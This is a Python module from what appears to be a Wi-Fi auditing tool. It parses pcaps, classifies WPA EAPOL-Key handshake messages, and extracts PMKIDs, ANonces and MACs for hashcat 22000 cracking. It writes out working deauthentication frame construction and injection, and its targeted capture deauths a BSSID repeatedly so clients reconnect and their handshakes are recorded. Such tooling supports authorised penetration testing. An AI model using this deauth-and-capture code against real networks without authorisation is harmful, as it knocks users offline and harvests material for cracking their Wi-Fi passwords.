"""Capture, injection and pcap inspection.

Everything here is stdlib-only (plus the project's own scan/rawsock code). The
EAPOL-Key inspection below deliberately avoids scapy: it parses just enough of
RSN EAPOL-Key frames to say whether a capture contains a real 4-way handshake
or a PMKID, which is what the operator actually needs to know.
"""

from __future__ import annotations

import struct
import sys
import threading
import time
from pathlib import Path

from .models import CaptureSummary, InjectionResult, InjectionTestResult
from .paths import resolve_outdir, unique_path
from .radio import Capability
from .scan import _sniff_frames, _strip_radiotap

PCAP_MAGIC = 0xA1B2C3D4
# Captured frames keep their radiotap headers, so DLT 127 (radiotap) is the
# honest linktype. The old value 105 (bare 802.11) misled every reader that
# tried to decode those headers as MAC frames.
LINKTYPE_IEEE802_11_RADIOTAP = 127
LINKTYPE_IEEE802_11 = LINKTYPE_IEEE802_11_RADIOTAP  # backwards-compatible name
EAPOL_ETHERTYPE = b"\x88\x8e"
_LLC_SNAP_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x00\x00" + EAPOL_ETHERTYPE
RADIOTAP_HEADER = b"\x00\x00\x08\x00\x00\x00\x00\x00"  # version 0, len 8, no fields

_KEY_INFO_INSTALL = 0x0040
_KEY_INFO_ACK = 0x0080
_KEY_INFO_MIC = 0x0100
_KEY_INFO_PAIRWISE = 0x0008
_KEY_INFO_ERROR = 0x0400

_PROBE_REQUEST = b"\x40\x00"  # management frame, subtype probe request
_PROBE_RESPONSE = 0x50


class InjectionUnsupportedError(RuntimeError):
    """The selected adapter cannot inject frames."""


def _pcap_write(path: Path, frames: list[tuple[float, bytes]]) -> None:
    """Write frames with the wall-clock time at which each was received."""
    with path.open("wb") as handle:
        handle.write(
            struct.pack("<IHHIIII", PCAP_MAGIC, 2, 4, 0, 0, 65535, LINKTYPE_IEEE802_11_RADIOTAP)
        )
        for received_at, raw in frames:
            seconds = int(received_at)
            microseconds = int((received_at - seconds) * 1_000_000)
            handle.write(struct.pack("<IIII", seconds, microseconds, len(raw), len(raw)))
            handle.write(raw)


def _pcap_endian(data: bytes) -> str | None:
    """Return the struct byte order of a classic pcap, or None if unknown."""
    if data[:4] == b"\xd4\xc3\xb2\xa1":
        return "<"
    if data[:4] == b"\xa1\xb2\xc3\xd4":
        return ">"
    return None


def _iter_pcap_frames(data: bytes):
    """Yield captured frames from a classic pcap, either byte order."""
    endian = _pcap_endian(data)
    if endian is None:
        return
    offset = 24
    while offset + 16 <= len(data):
        _, _, included, _ = struct.unpack_from(endian + "IIII", data, offset)
        offset += 16
        if included <= 0 or offset + included > len(data):
            return
        yield data[offset : offset + included]
        offset += included


def verify_capture(path: Path | str) -> bool:
    """True when *path* is a structurally valid classic pcap.

    A capture with no frames is still valid; use :func:`pcap_has_eapol` to
    distinguish "empty but well formed" from "contains EAPOL traffic".
    """
    data = Path(path).read_bytes()
    endian = _pcap_endian(data)
    if endian is None or len(data) < 24:
        return False
    offset = 24
    while offset + 16 <= len(data):
        _, _, included, _ = struct.unpack_from(endian + "IIII", data, offset)
        offset += 16
        if included <= 0 or offset + included > len(data):
            return False
        offset += included
    return True


def pcap_has_eapol(path: Path | str) -> bool:
    """True when at least one frame in a pcap carries the EAPOL ethertype."""
    return any(
        EAPOL_ETHERTYPE in frame
        for frame in _iter_pcap_frames(Path(path).read_bytes())
    )


def _extract_eapol_key(frame: bytes) -> bytes | None:
    """Return the EAPOL-Key body (after the 4-byte EAPOL header), if present."""
    body = _strip_radiotap(frame)
    index = body.find(_LLC_SNAP_EAPOL)
    if index >= 0:
        eapol = body[index + len(_LLC_SNAP_EAPOL) :]
    else:
        index = body.find(EAPOL_ETHERTYPE)
        if index < 0:
            return None
        eapol = body[index + len(EAPOL_ETHERTYPE) :]
    if len(eapol) < 4:
        return None
    etype = eapol[1]
    length = struct.unpack_from(">H", eapol, 2)[0]
    if etype != 3 or length <= 0:  # EAPOL-Key is type 3
        return None
    return eapol[4 : 4 + min(length, len(eapol) - 4)]


def _rsn_has_pmkid(value: bytes) -> bool:
    """True when an RSN IE carries at least one PMKID."""
    if len(value) < 6:  # version + group cipher suite
        return False
    offset = 6
    if offset + 2 > len(value):
        return False
    count = struct.unpack_from(">H", value, offset)[0]
    offset += 2 + 4 * count  # pairwise cipher suites
    if offset + 2 > len(value):
        return False
    count = struct.unpack_from(">H", value, offset)[0]
    offset += 2 + 4 * count  # AKM suites
    if offset + 2 > len(value):
        return False
    pmkids = struct.unpack_from(">H", value, offset)[0]
    return pmkids > 0 and len(value) >= offset + 2 + 16 * pmkids


def _key_data_has_pmkid(key_data: bytes) -> bool:
    offset = 0
    while offset + 2 <= len(key_data):
        ie_id = key_data[offset]
        length = key_data[offset + 1]
        value = key_data[offset + 2 : offset + 2 + length]
        if len(value) != length:
            break
        if ie_id == 48 and _rsn_has_pmkid(value):  # RSN IE
            return True
        offset += 2 + length
    return False


def extract_pmkid_from_rsn_ie(value: bytes) -> bytes | None:
    """Extract the first 16-byte PMKID from an RSN IE value.

    Layout: version(2) + group_cipher(4) + pairwise_count(2) + pairwise(4*n)
    + akm_count(2) + akm(4*m) + pmkid_count(2) + pmkid(16*p).
    """
    if len(value) < 6:
        return None
    offset = 6  # version + group cipher suite
    if offset + 2 > len(value):
        return None
    count = struct.unpack_from(">H", value, offset)[0]  # pairwise cipher suites
    offset += 2 + 4 * count
    if offset + 2 > len(value):
        return None
    count = struct.unpack_from(">H", value, offset)[0]  # AKM suites
    offset += 2 + 4 * count
    if offset + 2 > len(value):
        return None
    pmkid_count = struct.unpack_from(">H", value, offset)[0]
    offset += 2
    if pmkid_count == 0 or len(value) < offset + 16 * pmkid_count:
        return None
    return value[offset : offset + 16]


def _extract_pmkid_from_kde(key_data: bytes) -> bytes | None:
    """Pull the 16-byte PMKID from a KDE vendor IE (OUI 00:0f:ac, type 4)."""
    marker = b"\xdd"
    idx = 0
    while True:
        idx = key_data.find(marker, idx)
        if idx < 0 or idx + 2 >= len(key_data):
            return None
        length = key_data[idx + 1]
        kde = key_data[idx + 2 : idx + 2 + length]
        if len(kde) >= 20 and kde[:4] == b"\x00\x0f\xac\x04":  # PMKID KDE
            return kde[4:20]
        idx += 1


def extract_pmkid_from_key_data(key_data: bytes) -> bytes | None:
    """Extract the 16-byte PMKID from EAPOL-Key key data, if present.

    Tries the KDE vendor-IE format first, then parses the key data as IEs
    looking for an RSN IE (id 48) carrying a PMKID.
    """
    result = _extract_pmkid_from_kde(key_data)
    if result is not None:
        return result
    offset = 0
    while offset + 2 <= len(key_data):
        ie_id = key_data[offset]
        length = key_data[offset + 1]
        value = key_data[offset + 2 : offset + 2 + length]
        if len(value) != length:
            break
        if ie_id == 48:  # RSN IE
            result = extract_pmkid_from_rsn_ie(value)
            if result is not None:
                return result
        offset += 2 + length
    return None


def _eapol_key_nonce(body: bytes) -> str | None:
    """ANonce from an EAPOL-Key M1/M3 frame, as hex.

    From the Key Descriptor start: type(1) + key-info(2) + key-len(2) +
    replay-counter(8) places the 32-byte Key Nonce at ``[13:45]``.
    """
    if len(body) < 45:
        return None
    return body[13:45].hex()


def _classify_eapol_key(body: bytes, previous: str | None) -> tuple[str | None, bool]:
    """Classify one EAPOL-Key body as an M1-M4 message and detect a PMKID.

    M2 and M4 share the same key-info flags, so they are distinguished by the
    message that preceded them: M2 follows M1, M4 follows M3.
    """
    if len(body) < 87:
        return None, False
    info = struct.unpack_from(">H", body, 1)[0]
    key_data_len = struct.unpack_from(">H", body, 85)[0]
    key_data = body[87 : 87 + key_data_len]
    pmkid = len(key_data) == key_data_len and _key_data_has_pmkid(key_data)
    if info & _KEY_INFO_ERROR or not info & _KEY_INFO_PAIRWISE:
        return ("ERROR" if info & _KEY_INFO_ERROR else "GROUP"), pmkid
    ack = bool(info & _KEY_INFO_ACK)
    mic = bool(info & _KEY_INFO_MIC)
    install = bool(info & _KEY_INFO_INSTALL)
    if ack and not mic:
        return "M1", pmkid
    if ack and mic and install:
        return "M3", pmkid
    if mic and not ack:
        if previous == "M1":
            return "M2", pmkid
        if previous == "M3":
            return "M4", pmkid
        return "M2/M4", pmkid
    return "other", pmkid


def _essid_from_beacon(body: bytes) -> str | None:
    """SSID from a beacon / probe-response management frame, if present.

    The SSID element (id 0) is always the first tagged parameter, at offset 36
    = 24-byte MAC header + 12-byte fixed params (timestamp, interval, caps).
    """
    offset = 36
    if len(body) < offset + 2 or body[offset] != 0:
        return None
    length = body[offset + 1]
    ssid = body[offset + 2 : offset + 2 + length]
    if length == 0 or len(ssid) != length:
        return None
    try:
        return ssid.decode("utf-8")
    except UnicodeDecodeError:
        return None


def _message_pairs(rc_by_msg: dict[str, list[int]]) -> list[str]:
    """Crackable 4-way pairs, by the replay-counter relationship between frames.

    M1/M2 share a replay counter; M3 increments it by one; M3/M4 share it. A
    pair is reported when two frames carry the expected relationship.
    """
    m1, m2, m3, m4 = (rc_by_msg.get(k, []) for k in ("M1", "M2", "M3", "M4"))
    pairs: list[str] = []
    if any(a == b for a in m1 for b in m2):
        pairs.append("M1M2")
    if any(b + 1 == c for b in m2 for c in m3):
        pairs.append("M2M3")
    if any(c == d for c in m3 for d in m4):
        pairs.append("M3M4")
    return pairs


def summarize_capture(path: Path | str) -> CaptureSummary:
    """Inspect a pcap and report EAPOL-Key messages, PMKIDs, ESSID and BSSIDs.

    When a PMKID-bearing EAPOL-Key M1 is found, also extracts the PMKID value,
    ANonce and station/AP MACs so the capture can be expressed as a hashcat
    22000 PMKID line. Replay counters are collected to flag crackable 4-way
    message pairs.
    """
    summary = CaptureSummary()
    # Per-ANonce M1/M3 counts, to flag handshake-message retransmission (the
    # KRACK pre-condition). ANonce lives at EAPOL-Key body [13:45] and is the
    # stable per-handshake identity across retransmissions.
    nonce_seen: dict[str, dict[str, int]] = {"M1": {}, "M3": {}}
    # Replay counter (EAPOL-Key body [5:13]) per message, for pair validation.
    rc_by_msg: dict[str, list[int]] = {}
    for frame in _iter_pcap_frames(Path(path).read_bytes()):
        summary.frames += 1
        body = _strip_radiotap(frame)
        if len(body) >= 24:  # full 802.11 MAC header (FC+Dur+Addr1+Addr2+Addr3+SeqCtl)
            # Data frame: Addr1=STA, Addr2=AP(BSSID), Addr3=BSSID
            # Management frame: Addr2=BSSID
            sta_mac = ":".join(f"{byte:02x}" for byte in body[4:10])
            ap_mac = ":".join(f"{byte:02x}" for byte in body[10:16])
            bssid = ap_mac  # Addr2 is the BSSID for AP-originated frames
            if bssid not in ("00:00:00:00:00:00", "ff:ff:ff:ff:ff:ff"):
                summary.bssids.add(bssid)
                if summary.ap_mac is None and ap_mac not in (
                    "00:00:00:00:00:00",
                    "ff:ff:ff:ff:ff:ff",
                ):
                    summary.ap_mac = ap_mac
                if summary.sta_mac is None and sta_mac not in (
                    "00:00:00:00:00:00",
                    "ff:ff:ff:ff:ff:ff",
                ):
                    summary.sta_mac = sta_mac
            if summary.essid is None and body[0] in (0x80, 0x50):  # beacon / probe resp
                summary.essid = _essid_from_beacon(body)
        key = _extract_eapol_key(frame)
        if key is None:
            continue
        summary.eapol_frames += 1
        message, pmkid = _classify_eapol_key(
            key, summary.messages[-1] if summary.messages else None
        )
        if pmkid and summary.pmkid_value is None:
            key_data_len = struct.unpack_from(">H", key, 85)[0]
            key_data = key[87 : 87 + key_data_len]
            pmkid_bytes = extract_pmkid_from_key_data(key_data)
            if pmkid_bytes is not None:
                summary.pmkid_value = pmkid_bytes.hex()
                if summary.ap_nonce is None:
                    summary.ap_nonce = _eapol_key_nonce(key)
                summary.pmkid = True
        if message is not None:
            summary.eapol_key_frames += 1
            summary.messages.append(message)
            if message in ("M1", "M2", "M3", "M4") and len(key) >= 13:
                rc_by_msg.setdefault(message, []).append(int.from_bytes(key[5:13], "big"))
            if message in ("M1", "M3"):
                nonce = _eapol_key_nonce(key)
                if nonce is not None:
                    counts = nonce_seen[message]
                    counts[nonce] = counts.get(nonce, 0) + 1
    summary.retransmitted_m3 = sum(c - 1 for c in nonce_seen["M3"].values() if c > 1)
    summary.retransmitted_m1 = sum(c - 1 for c in nonce_seen["M1"].values() if c > 1)
    summary.message_pairs = _message_pairs(rc_by_msg)
    return summary


CAPTURE_PREFIXES = ("handshake-", "pmkid-")
MAX_EAPOL_FRAMES = 256


def prune_empty_captures(directory: Path | str | None = None) -> int:
    """Remove handshake/PMKID pcaps with no usable EAPOL frames.

    The menu runs this on exit so failed captures do not pile up in the
    output directory (ported from the GitHub-side rewrite).
    """
    root = Path(directory) if directory is not None else resolve_outdir()
    removed = 0
    if not root.is_dir():
        return removed
    for path in root.glob("*.pcap"):
        if not path.name.startswith(CAPTURE_PREFIXES):
            continue
        try:
            if not pcap_has_eapol(path):
                path.unlink()
                removed += 1
        except OSError:
            continue
    return removed


def _capture_eapol(
    cap: Capability, duration: float, prefix: str, outfile: str | None = None,
    verbose: int = 0, bssid: str | None = None, client: str | None = None,
    count: int = 3,
) -> Path:
    frames: list[tuple[float, bytes]] = []
    full = threading.Event()

    def on_frame(raw: bytes) -> None:
        if EAPOL_ETHERTYPE not in _strip_radiotap(raw):
            return
        frames.append((time.time(), raw))
        if verbose >= 2:
            body = _strip_radiotap(raw)
            if len(body) >= 24:
                sta = ":".join(f"{b:02x}" for b in body[4:10])
                ap = ":".join(f"{b:02x}" for b in body[10:16])
                key = _extract_eapol_key(raw)
                msg: str | None = "?"
                if key is not None:
                    msg, _ = _classify_eapol_key(key, None)
                print(
                    f"[verbose] EAPOL-Key {msg}  sta={sta}  ap={ap}",
                    file=sys.stderr,
                    flush=True,
                )
        if verbose >= 3:
            print(f"[verbose] raw: {raw.hex()}", file=sys.stderr, flush=True)
        if len(frames) >= MAX_EAPOL_FRAMES:
            full.set()

    # Targeted capture (ported from the GitHub-side rewrite): when a BSSID is
    # given, deauth it periodically so the client re-associates and the
    # handshake lands inside the capture window.
    stop = threading.Event()
    trigger: threading.Thread | None = None
    if bssid is not None:
        if not cap.can_inject:
            raise InjectionUnsupportedError(f"{cap.iface} cannot inject frames")
        frame = build_deauth(bssid, client or "ff:ff:ff:ff:ff:ff")
        announced = threading.Event()

        def force() -> None:
            for _ in range(count):
                try:
                    _send_frame(cap.iface, frame, verbose=verbose)
                except OSError:
                    pass
            announced.set()
            while not stop.wait(1.0):
                try:
                    _send_frame(cap.iface, frame, verbose=verbose)
                except OSError:
                    pass

        trigger = threading.Thread(target=force, daemon=True)
        trigger.start()
        announced.wait(timeout=2.0)

    try:
        _sniff_frames(cap.iface, on_frame, duration, stop=full.is_set)
    finally:
        stop.set()
        if trigger is not None:
            trigger.join(timeout=2.0)

    if outfile:
        path = Path(outfile).expanduser()
        path.parent.mkdir(parents=True, exist_ok=True)
    else:
        path = resolve_outdir() / f"{prefix}-{cap.iface}-{int(time.time())}.pcap"
    path = unique_path(path)
    _pcap_write(path, frames)
    return path


def capture_handshake(
    cap: Capability, duration: float, outfile: str | None = None,
    verbose: int = 0, bssid: str | None = None, client: str | None = None,
    count: int = 3,
) -> Path:
    return _capture_eapol(
        cap, duration, "handshake", outfile, verbose, bssid, client, count
    )


def capture_pmkid(
    cap: Capability, duration: float, outfile: str | None = None,
    verbose: int = 0, bssid: str | None = None, client: str | None = None,
    count: int = 3,
) -> Path:
    return _capture_eapol(
        cap, duration, "pmkid", outfile, verbose, bssid, client, count
    )


def build_deauth(bssid: str, client: str) -> bytes:
    bssid_bytes = bytes.fromhex(bssid.replace(":", ""))
    client_bytes = bytes.fromhex(client.replace(":", ""))
    reason_disassoc_inactivity = b"\x03\x00"
    return (
        b"\xc0\x00\x00\x00"
        + client_bytes
        + bssid_bytes
        + bssid_bytes
        + b"\x00\x00"
        + reason_disassoc_inactivity
    )


def _send_frame(iface: str, frame: bytes, verbose: int = 0) -> None:
    from .rawsock import send_frame

    send_frame(iface, frame)
    if verbose >= 2:
        print(
            f"[verbose] sent 802.11 frame on {iface} ({len(frame)} bytes)",
            file=sys.stderr,
            flush=True,
        )
        if verbose >= 3:
            print(f"[verbose] raw: {frame.hex()}", file=sys.stderr, flush=True)


def deauth(
    cap: Capability, bssid: str, client: str, count: int = 1,
    verbose: int = 0,
) -> InjectionResult:
    if not cap.can_inject:
        raise InjectionUnsupportedError(f"{cap.iface} cannot inject frames")
    frame = build_deauth(bssid, client)
    for index in range(1, count + 1):
        _send_frame(cap.iface, frame, verbose=verbose)
        if verbose >= 2:
            print(
                f"[verbose] deauth frame {index}/{count} "
                f"{bssid} -> {client}",
                file=sys.stderr,
                flush=True,
            )
    return InjectionResult(sent=count)


def local_mac(iface: str) -> str:
    """Read the adapter's MAC from sysfs (no external tool needed)."""
    try:
        value = Path("/sys/class/net", iface, "address").read_text().strip()
    except OSError as exc:
        raise OSError(f"cannot read the MAC address of {iface}: {exc}") from exc
    if len(value.split(":")) != 6:
        raise OSError(f"unexpected MAC address for {iface}: {value!r}")
    return value.lower()


def build_probe_request(bssid: str, source: str, ssid: str = "") -> bytes:
    """A radiotap-wrapped wildcard/directed 802.11 probe request."""
    destination = bytes.fromhex(bssid.replace(":", ""))
    address2 = bytes.fromhex(source.replace(":", ""))
    if len(destination) != 6 or len(address2) != 6:
        raise ValueError("probe request needs 6-byte MAC addresses")
    ssid_bytes = ssid.encode("utf-8")
    if len(ssid_bytes) > 32:
        raise ValueError("SSID is longer than 32 bytes")
    frame = (
        _PROBE_REQUEST
        + b"\x00\x00"  # duration
        + destination
        + address2
        + b"\xff\xff\xff\xff\xff\xff"  # BSSID
        + b"\x00\x00"  # sequence control
        + b"\x00" + bytes([len(ssid_bytes)]) + ssid_bytes  # SSID IE
    )
    return RADIOTAP_HEADER + frame


def injection_test(
    cap: Capability,
    count: int = 30,
    bssid: str | None = None,
    duration: float = 3.0,
    progress_fn=None,
) -> InjectionTestResult:
    """Send probe requests and look for probe responses on the same adapter.

    A response is real over-the-air evidence of injection — unlike the
    deauth path, which can only report that the kernel accepted the frame.
    """
    if not cap.can_inject:
        raise InjectionUnsupportedError(
            f"{cap.iface} cannot inject frames (no nl80211 'frame' command)"
        )
    source = local_mac(cap.iface)
    target = (bssid or "ff:ff:ff:ff:ff:ff").lower()
    target_bytes = bytes.fromhex(target.replace(":", ""))
    frame = build_probe_request(target, source)
    replies: set[str] = set()

    def on_frame(raw: bytes) -> None:
        body = _strip_radiotap(raw)
        if len(body) < 16 or body[0] != _PROBE_RESPONSE:
            return
        responder = body[10:16]
        if bssid and responder != target_bytes:
            return
        replies.add(":".join(f"{byte:02x}" for byte in responder))

    for sent in range(1, count + 1):
        _send_frame(cap.iface, frame)
        if progress_fn and (sent % 10 == 0 or sent == count):
            progress_fn(f"sent {sent}/{count} probe requests")
    _sniff_frames(cap.iface, on_frame, duration)
    if replies:
        evidence = f"{len(replies)} AP(s) answered the probes: delivery confirmed over the air"
    else:
        evidence = (
            "no probe responses seen: check channel, TX power and regulatory "
            "domain before trusting injection"
        )
    return InjectionTestResult(
        sent=count, replies=len(replies), bssids=replies, evidence=evidence
    )
